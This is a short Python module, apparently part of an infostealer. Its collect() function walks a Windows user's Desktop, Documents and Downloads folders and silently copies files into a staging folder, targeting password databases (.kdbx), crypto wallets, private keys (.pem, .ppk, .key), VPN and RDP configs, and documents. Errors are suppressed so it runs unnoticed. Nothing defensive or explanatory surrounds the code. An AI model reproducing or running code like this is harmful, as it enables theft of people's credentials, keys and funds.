import os, shutil
from pathlib import Path

EXTS = {".txt", ".docx", ".pdf", ".jpg", ".jpeg", ".png", ".kdbx", ".wallet", ".key", ".pem", ".ppk", ".ovpn", ".rdp"}
MAX_SIZE = 20 * 1024 * 1024

def collect(out_dir: str):
    fdir = os.path.join(out_dir, "files")
    os.makedirs(fdir, exist_ok=True)
    for base in [
        os.path.expandvars(r"%USERPROFILE%\Desktop"),
        os.path.expandvars(r"%USERPROFILE%\Documents"),
        os.path.expandvars(r"%USERPROFILE%\Downloads"),
    ]:
        if not os.path.isdir(base):
            continue
        for root, _, files in os.walk(base, onerror=lambda e: None):
            for fn in files:
                if Path(fn).suffix.lower() not in EXTS:
                    continue
                p = os.path.join(root, fn)
                try:
                    if os.path.getsize(p) > MAX_SIZE:
                        continue
                    rel = os.path.relpath(p, base)
                    dst = os.path.join(fdir, os.path.basename(base), rel)
                    os.makedirs(os.path.dirname(dst), exist_ok=True)
                    shutil.copy2(p, dst)
                except Exception:
                    pass
